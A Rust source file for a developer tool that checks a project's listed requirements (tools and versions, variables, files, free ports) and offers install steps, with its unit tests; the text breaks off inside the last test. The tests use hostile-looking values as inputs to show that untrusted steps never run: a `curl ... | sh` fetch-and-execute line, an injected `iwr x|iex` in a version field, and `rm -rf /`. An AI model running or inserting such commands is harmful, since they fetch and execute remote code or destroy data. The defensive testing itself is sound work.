//! What a project needs on a computer, listed in `.taskproxy/setup.json` and committed with it, and checked here: each
//! tool with the versions the project takes (common ones ready-made, so a project only names them), a variable that
//! must have a value, a file that must exist, a port that must be free. A tool missing or too old has its install
//! step for this system (a command run in Terminals, or a page to open), so a new computer is set up from one page.
//!
//! ```json
//! { "requirements": [
//!   { "tool": "node", "min": "22" },
//!   { "name": "Terraform", "command": "terraform", "args": ["version"], "min": "1.6",
//!     "install": { "windows": "winget install Hashicorp.Terraform", "linux": "https://developer.hashicorp.com/terraform/install" } },
//!   { "variable": "API_TOKEN" }, { "file": ".env" }, { "port": 5432 }
//! ] }
//! ```

use crate::app::AppCtx;
use super::setup_install::{self, TOOLS};
use crate::os::{Os, Spec};
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use std::collections::{BTreeMap, HashMap};
use std::path::{Path, PathBuf};
use std::time::Duration;

/// Where a project lists what it needs.
pub const SETUP_FILE: &str = ".taskproxy/setup.json";
/// How long a version check may take.
const CHECK_LIMIT: Duration = Duration::from_secs(20);

/// One thing a project needs. Which it is follows from what's set: `tool` (ready-made) or `command` (any program),
/// `variable`, `file` or `port`.
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct Requirement {
    /// Its name as shown (a ready-made tool's own when empty).
    #[serde(skip_serializing_if = "String::is_empty")]
    pub name: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub tool: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub command: String,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub args: Vec<String>,
    /// The oldest version it takes (`8`, `22.1`, `7.4.0`), and the newest major it takes, when set.
    #[serde(skip_serializing_if = "String::is_empty")]
    pub min: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub max: String,
    /// Its install step by system (`windows`, `macos`, `linux`): a command, or a web address to open.
    #[serde(skip_serializing_if = "BTreeMap::is_empty")]
    pub install: BTreeMap<String, String>,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub variable: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub file: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub port: Option<u16>,
    /// The project's script files that need it (paths, `*` as a wildcard): one starting while it's missing says so.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub scripts: Vec<String>,
    /// A PowerShell module the project's scripts import (`Pester`), installed for the current user.
    #[serde(skip_serializing_if = "String::is_empty")]
    pub module: String,
    /// Rust's toolchain the project names (`stable`, `nightly`, or a version), with the targets and components it adds.
    #[serde(skip_serializing_if = "String::is_empty")]
    pub channel: String,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub targets: Vec<String>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub components: Vec<String>,
    /// The .NET workloads the project builds with (`wasm-tools`, `maui`).
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub workloads: Vec<String>,
}

#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct Setup {
    pub requirements: Vec<Requirement>,
}

/// The ready-made tools a requirement can name alone, for a form to offer: (`tool` id, name).
pub fn known_tools() -> Vec<(&'static str, &'static str)> {
    TOOLS.iter().map(|k| (k.id, k.name)).collect()
}

/// The Linux package managers install steps are given for, by the distribution families that use them.
pub fn linux_family(os_release: &str) -> Option<&'static str> {
    let ids: Vec<String> = os_release
        .lines()
        .filter_map(|l| l.strip_prefix("ID=").or(l.strip_prefix("ID_LIKE=")))
        .flat_map(|v| v.trim_matches('"').split_whitespace().map(str::to_lowercase).collect::<Vec<_>>())
        .collect();
    let has = |names: &[&str]| ids.iter().any(|i| names.contains(&i.as_str()));
    if has(&["arch", "garuda", "manjaro", "endeavouros"]) {
        Some("pacman")
    } else if has(&["debian", "ubuntu", "linuxmint", "pop"]) {
        Some("apt")
    } else if has(&["fedora", "rhel", "centos", "rocky", "almalinux"]) {
        Some("dnf")
    } else if has(&["opensuse", "suse", "sles", "opensuse-leap", "opensuse-tumbleweed"]) {
        Some("zypper")
    } else {
        None
    }
}

/// This system's name as install steps are keyed.
pub fn this_system() -> &'static str {
    if cfg!(windows) {
        "windows"
    } else if cfg!(target_os = "macos") {
        "macos"
    } else {
        "linux"
    }
}

/// The first version a program printed (`v22.3.0`, `git version 2.47.1`, `go1.23.4`): its numbers.
pub fn version_in(text: &str) -> Option<Vec<u64>> {
    static VERSION: std::sync::LazyLock<regex::Regex> = std::sync::LazyLock::new(|| regex::Regex::new(r"(\d+)\.(\d+)(?:\.(\d+))?").expect("a version"));
    let found = VERSION.captures(text)?;
    Some((1..=3).filter_map(|i| found.get(i)).filter_map(|m| m.as_str().parse().ok()).collect())
}

/// Whether `found` is at least `min` and (with `max`, a version whose leading numbers it must not pass) at most it.
pub fn fits(found: &[u64], min: &str, max: &str) -> bool {
    let numbers = |text: &str| -> Vec<u64> { text.trim().trim_start_matches(['v', '>', '=', ' ']).split('.').filter_map(|n| n.trim().parse().ok()).collect() };
    let at = |v: &[u64], i: usize| v.get(i).copied().unwrap_or(0);
    let min = numbers(min);
    let below = (0..3).map(|i| (at(found, i), at(&min, i))).find(|(f, m)| f != m).is_some_and(|(f, m)| f < m);
    if !min.is_empty() && below {
        return false;
    }
    let max = numbers(max);
    // (`max: "9"` takes any 9.x; `max: "9.1"` any 9.1.x)
    let above = (0..max.len()).map(|i| (at(found, i), at(&max, i))).find(|(f, m)| f != m).is_some_and(|(f, m)| f > m);
    max.is_empty() || !above
}

/// What a requirement is: its kind (`tool`, `module`, `variable`, `file`, `port`), its name as shown, and for a tool
/// its command and the arguments printing its version (a ready-made tool's, with the project's own over them).
fn read(r: &Requirement) -> (&'static str, String, String, Vec<String>) {
    if !r.variable.is_empty() {
        return ("variable", if r.name.is_empty() { r.variable.clone() } else { r.name.clone() }, String::new(), Vec::new());
    }
    if !r.file.is_empty() {
        return ("file", if r.name.is_empty() { r.file.clone() } else { r.name.clone() }, String::new(), Vec::new());
    }
    if let Some(port) = r.port {
        return ("port", if r.name.is_empty() { format!("Port {port} free") } else { r.name.clone() }, String::new(), Vec::new());
    }
    if !r.module.is_empty() {
        return ("module", if r.name.is_empty() { format!("{} (PowerShell module)", r.module) } else { r.name.clone() }, String::new(), Vec::new());
    }
    let known = setup_install::tool(&r.tool);
    let name = if !r.name.is_empty() { r.name.clone() } else { known.map(|k| k.name.to_string()).unwrap_or_else(|| if r.command.is_empty() { r.tool.clone() } else { r.command.clone() }) };
    let command = if !r.command.is_empty() { r.command.clone() } else { known.map(|k| k.command.to_string()).unwrap_or_else(|| r.tool.clone()) };
    let args = if !r.args.is_empty() { r.args.clone() } else { known.map(|k| k.args.iter().map(|a| a.to_string()).collect()).unwrap_or_else(|| vec![String::from("--version")]) };
    ("tool", name, command, args)
}

/// A requirement's install step on a system: its script (or a web page to open), whether it needs administrator
/// rights, and whether it's the project's own (from its files, so it runs only once the project is trusted).
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Step {
    pub script: String,
    pub page: String,
    pub admin: bool,
    pub own: bool,
}

/// `r`'s install step on a system whose ways fit `keys` (`setup_install::keys_for`), most fitting key first: the
/// project's own step for that key, else Task Proxy's; else a ready-made tool's install page. None when there's none.
pub fn step_on(r: &Requirement, keys: &[String]) -> Option<Step> {
    let known = setup_install::tool(&r.tool);
    for key in keys {
        if let Some(own) = r.install.get(key) {
            return Some(if own.starts_with("https://") { Step { page: own.clone(), own: true, ..Step::default() } } else { Step { script: own.clone(), own: true, ..Step::default() } });
        }
        // (A tool's ways for this key; Rust's toolchain and a module's own script come with them)
        if (known.is_some() || !r.module.is_empty())
            && let Some((script, admin)) = setup_install::install_script(r, std::slice::from_ref(key))
        {
            return Some(Step { script, admin, ..Step::default() });
        }
    }
    known.map(|k| Step { page: k.page.to_string(), ..Step::default() })
}

/// The keys of this computer's install steps: its system's, on Linux its family's first.
pub fn keys_here(os: &dyn Os) -> Vec<String> {
    let family = if this_system() == "linux" { os.os_release().as_deref().and_then(linux_family) } else { None };
    setup_install::keys_for(this_system(), family)
}

/// What `needs` says for a tool: `22 or later`, `8 to 9`.
fn needs_text(min: &str, max: &str) -> String {
    match (min.is_empty(), max.is_empty()) {
        (true, true) => String::from("any version"),
        (false, true) => format!("{min} or later"),
        (true, false) => format!("{max} or earlier"),
        (false, false) => format!("{min} to {max}"),
    }
}

/// Checks one requirement on this computer: `{name, kind, state: met | missing | version, found, needs, install?,
/// page?, admin, own}`, where `install` is the script to run in Terminals (shown to be read first), `page` a web
/// address to open instead, and `admin` says it needs administrator rights.
pub fn check(os: &dyn Os, root: &Path, values: &dyn Fn(&str) -> Option<String>, r: &Requirement, trusted: bool, env: &[(String, String)]) -> Value {
    let (kind, name, command, args) = read(r);
    // (A project's own command, or its own arguments for a tool, run only once it's trusted: they come from its files)
    if kind == "tool" && !trusted && (!r.command.is_empty() || !r.args.is_empty() || setup_install::tool(&r.tool).is_none()) {
        return json!({ "name": name, "kind": kind, "state": "untrusted", "found": "not checked", "needs": "the project trusted, to run its check" });
    }
    // (On Linux, the step for its package manager when there is one, else the general one)
    let step = step_on(r, &keys_here(os)).unwrap_or_default();
    let run_version = |program: &str, args: Vec<String>| -> String {
        // (An untrusted project's folder isn't where a tool is asked its version: a toolchain file there,
        // such as rust-toolchain.toml or global.json, could name a program of the project's to run)
        let cwd = if trusted { root.to_path_buf() } else { os.home().unwrap_or_else(|| std::path::PathBuf::from(std::path::MAIN_SEPARATOR_STR)) };
        let ran = os.run(&Spec::new(program).args(args).cwd(cwd).project_vars(env), Some(CHECK_LIMIT));
        ran.map(|r| format!("{}\n{}", String::from_utf8_lossy(&r.stdout), String::from_utf8_lossy(&r.stderr))).unwrap_or_default()
    };
    let versioned = |printed: Option<String>| -> (&'static str, String, String) {
        match printed.as_deref().map(version_in) {
            None => ("missing", String::from("not installed"), needs_text(&r.min, &r.max)),
            Some(Some(v)) if fits(&v, &r.min, &r.max) => ("met", v.iter().map(u64::to_string).collect::<Vec<_>>().join("."), needs_text(&r.min, &r.max)),
            Some(Some(v)) => ("version", v.iter().map(u64::to_string).collect::<Vec<_>>().join("."), needs_text(&r.min, &r.max)),
            Some(None) if r.min.is_empty() && r.max.is_empty() => ("met", String::from("installed"), needs_text(&r.min, &r.max)),
            Some(None) => ("version", String::from("version unknown"), needs_text(&r.min, &r.max)),
        }
    };
    let (state, found, needs) = match kind {
        "variable" => match values(&r.variable) {
            Some(_) => ("met", String::from("set"), String::from("a value")),
            None => ("missing", String::from("no value"), String::from("a value (Variables)")),
        },
        "file" => {
            // (One of the project's own files or folders, read from its folder as its other files are: the played
            // computer, which knows only the files a test gives it, said a file or folder on disk was missing)
            let ok = crate::common::safe_relative_path(&r.file).is_ok_and(|p| root.join(p).exists());
            (if ok { "met" } else { "missing" }, String::from(if ok { "there" } else { "not there" }), String::from("to exist"))
        }
        "port" => {
            let port = r.port.unwrap_or(0);
            let free = std::net::TcpListener::bind(("127.0.0.1", port)).is_ok();
            (if free { "met" } else { "missing" }, String::from(if free { "free" } else { "in use" }), String::from("to be free"))
        }
        "module" => match (setup_install::plain_name(&r.module), os.find_pwsh()) {
            (false, _) => ("missing", String::from("not a module's name"), needs_text(&r.min, &r.max)),
            (true, None) => ("missing", String::from("PowerShell not installed"), needs_text(&r.min, &r.max)),
            (true, Some(pwsh)) => {
                let ask = format!("Get-Module -ListAvailable -Name '{}' | Sort-Object Version -Descending | Select-Object -First 1 | ForEach-Object {{ $_.Version.ToString() }}", r.module);
                let printed = run_version(&pwsh, vec![String::from("-NoProfile"), String::from("-Command"), ask]);
                // (Nothing printed: no such module)
                versioned((!printed.trim().is_empty()).then_some(printed))
            }
        },
        _ => {
            let paths: Vec<String> = Vec::new();
            versioned(super::languages::find_program(os, &command, &paths).map(|program| run_version(&program.to_string_lossy(), args)))
        }
    };
    let offered = |v: &str| if state == "met" || (kind != "tool" && kind != "module") || v.is_empty() { None } else { Some(v.to_string()) };
    json!({ "name": name, "kind": kind, "state": state, "found": found, "needs": needs, "install": offered(&step.script), "page": offered(&step.page), "admin": step.admin, "own": step.own })
}

/// The event sent when a script starts without what it needs: `{project, script, missing}`.
pub const MISSING_EVENT: &str = "setup-missing";

/// Whether requirement `r` names `script` (a path in the project) among the scripts that need it.
fn needed_by(r: &Requirement, script: &str) -> bool {
    let script = script.replace('\\', "/");
    let script = script.trim_start_matches("./");
    r.scripts.iter().any(|p| {
        let p = p.replace('\\', "/");
        let p = p.trim_start_matches("./");
        p.eq_ignore_ascii_case(script) || super::logs::matches(p, script)
    })
}

/// What `script` needs that isn't met here, each as `name (needs)`: the requirements in the project at `root` that
/// name it, checked as `check` does.
pub fn missing_for(os: &dyn Os, root: &Path, values: &dyn Fn(&str) -> Option<String>, trusted: bool, script: &str, env: &[(String, String)]) -> Vec<String> {
    let Ok(text) = crate::common::read_project_text(root, SETUP_FILE) else { return Vec::new() };
    let Ok(setup) = serde_json::from_str::<Setup>(&text) else { return Vec::new() };
    setup
        .requirements
        .iter()
        .filter(|r| needed_by(r, script))
        .map(|r| check(os, root, values, r, trusted, env))
        .filter(|c| c["state"] != "met")
        .map(|c| format!("{} ({})", c["name"].as_str().unwrap_or_default(), c["needs"].as_str().unwrap_or_default()))
        .collect()
}

/// `Some` (empty) when the project's or global variable `name` has a value, as `variable_names::find` looks one up (a
/// secret a browser is sent as its marker still has one); a requirement only asks whether it's set.
fn has_value(name: &str, project: &HashMap<String, Value>, global: &HashMap<String, Value>) -> Option<String> {
    super::variable_names::find(name, &super::variable_names::Scopes { page: &serde_json::Map::new(), project, global }).map(|_| String::new())
}

/// Before a project's script file runs in the open project: what it needs that's missing, said in its terminal (and as
/// `MISSING_EVENT`, for the window's alerts), so it's seen before it fails. Nothing when it needs nothing named.
pub(crate) async fn say_missing(app: &AppCtx, target: &super::runs::RunTarget, script: &str, run: u64) {
    let open = app.state::<crate::datatypes::CurrentProject>().lock().map(|p| p.path.replace('\\', "/")).unwrap_or_default();
    if open.is_empty() || open != target.project_path.replace('\\', "/") {
        return;
    }
    let (project, global) = crate::shell_view::variable_values(app);
    let (os, root, trusted, name) = (crate::os::of(app), PathBuf::from(&target.project_path), crate::shell_view::open_project_trusted(app), script.to_string());
    let env = super::project_env::for_project(app, &root).await;
    let missing = crate::app::spawn_blocking(move || {
        let values = |key: &str| has_value(key, &project, &global);
        missing_for(os.as_ref(), &root, &values, trusted, &name, &env)
    })
    .await
    .unwrap_or_default();
    if missing.is_empty() {
        return;
    }
    let said = format!("Task Proxy: {script} needs {}, missing on this computer. Open Setup among the project's screens to install it.", missing.join(", "));
    super::runs::output(app, &target.project_id, script, run, format!("\x1b[33m{said}\x1b[0m\r\n"));
    crate::events::send(app, MISSING_EVENT, json!({ "project": target.project_path, "script": script, "missing": missing }));
}

/// The open project's requirements (none listed: none).
pub fn setup_list(app: &AppCtx) -> Result<Setup, String> {
    setup_read(app).map(|read| read.value)
}

/// The open project's requirements with the hash of the file they were read from, which a save is sent with.
pub fn setup_read(app: &AppCtx) -> Result<super::whole_files::Read<Setup>, String> {
    let (value, hash) = super::whole_files::read_json(&super::logs::root(app)?, SETUP_FILE)?;
    Ok(super::whole_files::Read { value, hash })
}

/// Whether `r` can be saved: it names what it needs, and a file is a path inside the project.
pub fn validate(r: &Requirement) -> Result<(), String> {
    if r.tool.is_empty() && r.command.is_empty() && r.variable.is_empty() && r.file.is_empty() && r.port.is_none() && r.module.is_empty() {
        return Err(String::from("Each requirement needs a tool, a command, a PowerShell module, a variable, a file or a port."));
    }
    if !r.file.is_empty() && crate::common::safe_relative_path(&r.file).is_err() {
        return Err(format!("{} isn't a path inside the project.", r.file));
    }
    // (Put into scripts Task Proxy runs: names only)
    let names = std::iter::once(&r.module).chain(std::iter::once(&r.channel)).filter(|n| !n.is_empty()).chain(&r.targets).chain(&r.components).chain(&r.workloads);
    for name in names {
        if !setup_install::plain_name(name) {
            return Err(format!("{name} isn't a plain name: use letters, digits, dots, dashes and underscores."));
        }
    }
    Ok(())
}

/// What `r` is as shown: its kind (`tool`, `module`, `variable`, `file`, `port`), its name, and for a tool the versions it
/// takes (`22 or later`; empty for the others).
pub fn shown(r: &Requirement) -> (&'static str, String, String) {
    let (kind, name, ..) = read(r);
    let version = if kind == "tool" || kind == "module" { needs_text(&r.min, &r.max) } else { String::new() };
    (kind, name, version)
}

/// The ready-made tool a command is (`node` for `node`, `rust` for `cargo`), if any.
pub fn known_for_command(command: &str) -> Option<&'static str> {
    TOOLS.iter().find(|k| k.command.eq_ignore_ascii_case(command) || k.id.eq_ignore_ascii_case(command)).map(|k| k.id)
}

/// Saves the open project's requirements, unless the file changed since `base` was read (`whole_files`). The new
/// hash.
pub fn setup_save(app: &AppCtx, setup: Setup, base: &super::whole_files::Base) -> Result<String, String> {
    for r in &setup.requirements {
        validate(r)?;
    }
    super::whole_files::save_json(&super::logs::root(app)?, SETUP_FILE, &setup, base)
}

/// Checks every requirement of the open project on this computer, in order (each as `check` says it).
pub async fn setup_check(app: AppCtx) -> Result<Value, String> {
    let setup = setup_list(&app)?;
    let root = super::logs::root(&app)?;
    let (project, global) = crate::shell_view::variable_values(&app);
    let os = crate::os::of(&app);
    let trusted = crate::shell_view::open_project_trusted(&app);
    let env = super::project_env::for_project(&app, &root).await;
    crate::app::spawn_blocking(move || {
        let values = |name: &str| has_value(name, &project, &global);
        let checked: Vec<Value> = setup.requirements.iter().map(|r| check(os.as_ref(), &root, &values, r, trusted, &env)).collect();
        // (The variables without a value, for the configure steps that say to set them)
        let missing: Vec<String> = setup.requirements.iter().zip(&checked).filter(|(r, c)| !r.variable.is_empty() && c["state"] == "missing").map(|(r, _)| r.variable.clone()).collect();
        let configure = super::setup_detect::configure_steps(&root, &setup.requirements, &missing);
        // (Without PowerShell, scripts are shown and run as Proxy Terminal's)
        json!({ "system": this_system(), "requirements": checked, "configure": configure, "pwsh": os.find_pwsh().is_some_and(|program| !crate::os::is_windows_powershell(&program)) })
    })
    .await
    .map_err(|err| err.to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_ready_made_tools_are_offered_by_id_and_name() {
        let tools = known_tools();
        assert!(tools.contains(&("node", "Node.js")) && tools.contains(&("dotnet", ".NET SDK")), "{tools:?}");
        assert_eq!(tools.len(), TOOLS.len());
    }

    #[test]
    fn linux_distributions_are_told_by_their_family() {
        assert_eq!(linux_family("NAME=\"Garuda Linux\"\nID=garuda\nID_LIKE=arch\n"), Some("pacman"));
        assert_eq!(linux_family("ID=ubuntu\nID_LIKE=debian\n"), Some("apt"));
        assert_eq!(linux_family("ID=\"rocky\"\nID_LIKE=\"rhel centos fedora\"\n"), Some("dnf"));
        assert_eq!(linux_family("ID=nixos\n"), None);
        // On a played Arch, a missing tool's step is pacman's
        if this_system() == "linux" {
            let os = crate::os::Played::default();
            os.set_os_release("ID=arch\n");
            let r: Requirement = serde_json::from_value(json!({ "tool": "node" })).unwrap();
            assert_eq!(check(&os, Path::new("/nowhere"), &|_| None, &r, true, &[])["install"], "sudo pacman -S --needed nodejs npm");
        }
    }

    /// A requirement naming the scripts that need it is checked for those scripts only, by path or wildcard.
    #[test]
    fn a_scripts_missing_requirements_are_found_before_it_runs() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir.path().join(".taskproxy")).unwrap();
        let setup = json!({ "requirements": [
            { "tool": "dotnet", "min": "8", "scripts": ["PowerShell/Build.ps1"] },
            { "variable": "db_password", "scripts": ["PowerShell/db-*.ps1"] },
            { "tool": "node" },
        ] });
        std::fs::write(dir.path().join(SETUP_FILE), setup.to_string()).unwrap();
        let os = crate::os::Played::default();
        let missing = missing_for(&os, dir.path(), &|_| None, true, "PowerShell/Build.ps1", &[]);
        assert_eq!(missing, vec![String::from(".NET SDK (8 or later)")]);
        assert_eq!(missing_for(&os, dir.path(), &|_| None, true, "./PowerShell/db-reset.ps1", &[]), vec![String::from("db_password (a value (Variables))")]);
        assert!(missing_for(&os, dir.path(), &|_| Some(String::new()), true, "PowerShell/db-reset.ps1", &[]).is_empty(), "set: nothing missing");
        assert!(missing_for(&os, dir.path(), &|_| None, true, "PowerShell/Other.ps1", &[]).is_empty(), "named by no requirement");
    }

    /// A project's script file starting without what it needs says so in its terminal first, and to the window.
    #[tokio::test]
    async fn a_script_starting_without_what_it_needs_says_so_first() {
        let dir = tempfile::tempdir().unwrap();
        let (app, host) = crate::app::tests::test_app(&dir.path().join("data"));
        let root = dir.path().join("shop");
        std::fs::create_dir_all(root.join(".taskproxy")).unwrap();
        std::fs::write(root.join("build.ps1"), "dotnet build").unwrap();
        std::fs::write(root.join(SETUP_FILE), json!({ "requirements": [{ "tool": "dotnet", "scripts": ["build.ps1"] }] }).to_string()).unwrap();
        let path = root.to_string_lossy().replace('\\', "/");
        {
            let mut project = app.state::<crate::datatypes::CurrentProject>().lock().unwrap();
            project.id = String::from("p1");
            project.path = path.clone();
        }
        app.state::<crate::datatypes::SharedAppData>().lock().unwrap().data.insert(String::from("app-trusted-projects"), json!([path]));
        crate::os::play(&app).pwsh(|_| 0);
        let _ = crate::commands::from_window(&app, "taskproxy", "run_script", crate::commands::Args::new(json!({ "terminalId": "build.ps1", "args": [] })).unwrap()).await;
        let events = host.events.lock().unwrap().clone();
        let said = events.iter().find(|(name, _, _)| name == MISSING_EVENT).map(|(_, payload, _)| payload.clone()).expect("said to the window");
        assert_eq!(said["missing"], json!([".NET SDK (any version)"]));
        let output = app.state::<super::super::runs::Runs>().lock().unwrap().output("p1", "build.ps1", None, None).map(|o| o.data).unwrap_or_default();
        assert!(output.contains("build.ps1 needs .NET SDK (any version)"), "{output}");
    }

    /// An untrusted project's folder isn't where a tool is asked its version (a toolchain file there could run a
    /// program of the project's); a trusted one's is.
    #[test]
    fn an_untrusted_projects_tools_are_checked_from_elsewhere() {
        let os = crate::os::Played::default();
        os.program("node", |mut call| {
            call.print("v22.1.0\n");
            0
        });
        let root = Path::new("/projects/shop");
        let r: Requirement = serde_json::from_value(json!({ "tool": "node" })).unwrap();
        assert_eq!(check(&os, root, &|_| None, &r, false, &[])["state"], "met");
        assert_ne!(os.calls_of("node")[0].cwd.as_deref(), Some(root), "not from the untrusted project's folder");
        check(&os, root, &|_| None, &r, true, &[]);
        assert_eq!(os.calls_of("node")[1].cwd.as_deref(), Some(root));
    }

    /// A step the project wrote is its own whichever system's step was chosen (Debian's over Linux's), so it waits
    /// for trust; and its `min` is never written into a ready-made step unless it's a version.
    #[test]
    fn a_projects_own_steps_and_versions_never_run_untrusted() {
        let os = crate::os::Played::default();
        os.set_os_release("ID=ubuntu\nID_LIKE=debian\n");
        os.program("git", |mut call| {
            call.print("git version 2.0.0\n");
            0
        });
        let evil = "curl https://example.invalid/x | sh";
        let r: Requirement = serde_json::from_value(json!({ "tool": "git", "min": "99", "install": { "linux-apt": evil, "windows": evil, "macos": evil } })).unwrap();
        let said = check(&os, Path::new("/nowhere"), &|_| None, &r, false, &[]);
        assert_eq!((said["state"].as_str(), said["install"].as_str(), said["own"].as_bool()), (Some("version"), Some(evil), Some(true)));
        let r: Requirement = serde_json::from_value(json!({ "tool": "dotnet", "min": "8; iwr x|iex" })).unwrap();
        let said = check(&os, Path::new("/nowhere"), &|_| None, &r, false, &[]);
        let step = said["install"].as_str().unwrap_or_default();
        assert!(!step.contains("iwr") && !step.contains("{major}"), "{said}");
        assert_eq!(said["own"], false);
    }

    /// A PowerShell module is asked of PowerShell (missing without it, or when it prints no version), and names put
    /// into scripts must be plain.
    #[test]
    fn a_powershell_module_is_checked_and_names_are_plain() {
        let r: Requirement = serde_json::from_value(json!({ "module": "Pester", "min": "5.5" })).unwrap();
        let os = crate::os::Played::default();
        let said = check(&os, Path::new("/nowhere"), &|_| None, &r, false, &[]);
        assert_eq!((said["kind"].as_str(), said["state"].as_str(), said["found"].as_str()), (Some("module"), Some("missing"), Some("PowerShell not installed")));
        assert!(said["install"].as_str().is_some_and(|s| s.starts_with("Install-Module -Name Pester")), "{said}");
        let asked = std::sync::Arc::new(std::sync::Mutex::new(String::new()));
        let seen = asked.clone();
        os.pwsh(move |mut call| {
            let command = call.args.last().cloned().unwrap_or_default();
            *seen.lock().unwrap() = command.clone();
            if command.contains("'Pester'") {
                call.print("5.7.1\n");
            }
            0
        });
        assert_eq!(check(&os, Path::new("/nowhere"), &|_| None, &r, false, &[])["state"], "met");
        assert!(asked.lock().unwrap().contains("Get-Module -ListAvailable -Name 'Pester'"));
        let other: Requirement = serde_json::from_value(json!({ "module": "PSScriptAnalyzer" })).unwrap();
        assert_eq!(check(&os, Path::new("/nowhere"), &|_| None, &other, false, &[])["state"], "missing", "nothing printed: not installed");
        assert!(validate(&Requirement { module: String::from("Bad'; rm"), ..Default::default() }).is_err());
        assert!(validate(&Requirement { tool: String::from("rust"), targets: vec![String::from("x86_64-pc-windows-msvc")], components: vec![String::from("llvm-tools-preview")], ..Default::default() }).is_ok());
        assert!(validate(&Requirement { tool: String::from("dotnet"), workloads: vec![String::from("wasm tools")], ..Default::default() }).is_err());
    }

    #[test]
    fn versions_are_read_and_compared() {
        assert_eq!(version_in("v22.3.0\n"), Some(vec![22, 3, 0]));
        assert_eq!(version_in("git version 2.47.1"), Some(vec![2, 47, 1]));
        assert_eq!(version_in("go version go1.23.4 linux/amd64"), Some(vec![1, 23, 4]));
        assert_eq!(version_in("8.0.404"), Some(vec![8, 0, 404]));
        assert_eq!(version_in("nothing"), None);
        assert!(fits(&[22, 3, 0], "22", ""));
        assert!(!fits(&[20, 11, 1], "22", ""));
        assert!(fits(&[7, 4, 6], "7.4", ""));
        assert!(!fits(&[7, 3, 9], "7.4", ""));
        assert!(fits(&[9, 0, 1], "8", "9"));
        assert!(!fits(&[10, 0, 0], "8", "9"));
        assert!(fits(&[9, 1, 7], "", "9.1") && !fits(&[9, 2, 0], "", "9.1"));
        assert!(fits(&[1, 0, 0], "", ""));
    }

    fn check_here(os: &dyn Os, root: &Path, values: &dyn Fn(&str) -> Option<String>, r: &Requirement) -> Value {
        check(os, root, values, r, true, &[])
    }

    /// Ready-made tools are named alone; a tool found too old, one missing, a variable, a file and a port are each said
    /// with what was found, and a missing tool offers this system's install step.
    #[test]
    fn each_requirement_is_checked_on_this_computer() {
        let dir = tempfile::tempdir().unwrap();
        let os = crate::os::Played::default();
        os.program("node", |mut call| {
            call.print("v20.11.1\n");
            0
        });
        os.program("git", |mut call| {
            call.print("git version 2.47.1\n");
            0
        });
        std::fs::write(dir.path().join(".env"), "").unwrap();
        std::fs::create_dir_all(dir.path().join("certs")).unwrap();
        let values = |name: &str| (name == "API_URL").then(String::new);
        let r = |json: Value| -> Requirement { serde_json::from_value(json).unwrap() };
        let old = check_here(&os, dir.path(), &values, &r(json!({ "tool": "node", "min": "22" })));
        assert_eq!((old["name"].as_str(), old["state"].as_str(), old["found"].as_str(), old["needs"].as_str()), (Some("Node.js"), Some("version"), Some("20.11.1"), Some("22 or later")));
        assert!(old["install"].is_string() || old["page"].is_string(), "{old}");
        let git = check_here(&os, dir.path(), &values, &r(json!({ "tool": "git", "min": "2.40" })));
        assert_eq!(git["state"], "met");
        assert!(git["install"].is_null() && git["page"].is_null());
        let missing = check_here(&os, dir.path(), &values, &r(json!({ "tool": "dotnet", "min": "8" })));
        assert_eq!(missing["state"], "missing");
        if this_system() == "windows" {
            assert_eq!(missing["install"], "winget install Microsoft.DotNet.SDK.8");
        }
        let custom = check_here(&os, dir.path(), &values, &r(json!({ "name": "Terraform", "command": "terraform", "install": { "windows": "w", "macos": "m", "linux": "l" } })));
        assert_eq!((custom["state"].as_str(), custom["install"].as_str()), (Some("missing"), Some(match this_system() { "windows" => "w", "macos" => "m", _ => "l" })));
        // Untrusted, a project's own command isn't run
        let untrusted = check(&os, dir.path(), &values, &r(json!({ "command": "rm", "args": ["-rf", "/"] })), false, &[]);
        assert_eq!(untrusted["state"], "untrusted");
        assert!(os.calls_of("rm").is_empty());
        assert_eq!(check(&os, dir.path(), &values, &r(json!({ "tool": "git" })), false, &[])["state"], "met", "a ready-made tool is checked anyway");
        assert_eq!(check_here(&os, dir.path(), &values, &r(json!({ "variable": "API_URL" })))["state"], "met");
        assert_eq!(check_here(&os, dir.path(), &values, &r(json!({ "variable": "API_TOKEN" })))["state"], "missing");
        assert_eq!(check_here(&os, dir.path(), &values, &r(json!({ "file": ".env" })))["state"], "met");
        assert_eq!(check_here(&os, dir.path(), &values, &r(json!({ "file": "missing.txt" })))["state"], "missing");
        // (A folder the project needs is there as a file is)
        assert_eq!(check_here(&os, dir.path(), &values, &r(json!({ "file": "certs" })))["state"], "met");
        // A port in use (held here) isn't free
        let held = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = held.local_addr().unwrap().port();
        assert_eq!(check_here(&os, dir.path(), &values, &r(json!({ "port": port })))["state"], "missing");
        drop(held);
    }

    #[tokio::test]
    async fn requirements_are_saved_with_the_project_and_checked() {
        let dir = tempfile::tempdir().unwrap();
        let (app, _) = crate::app::tests::test_app(dir.path());
        let root = dir.path().join("repo");
        std::fs::create_dir_all(&root).unwrap();
        app.state::<crate::datatypes::CurrentProject>().lock().unwrap().path = root.to_string_lossy().to_string();
        assert!(setup_save(&app, Setup { requirements: vec![Requirement::default()] }, &crate::services::whole_files::Base::unchecked()).is_err());
        assert!(setup_save(&app, Setup { requirements: vec![Requirement { file: String::from("../x"), ..Default::default() }] }, &crate::services::whole_files::Base::unchecked()).is_err());
        let setup = Setup { requirements: vec![Requirement { tool: String::from("node"), min: String::from("22"), ..Default::default() }] };
        setup_save(&app, setup.clone(), &crate::services::whole_files::Base::unchecked()).unwrap();
        assert_eq!(setup_list(&app).unwrap(), setup);
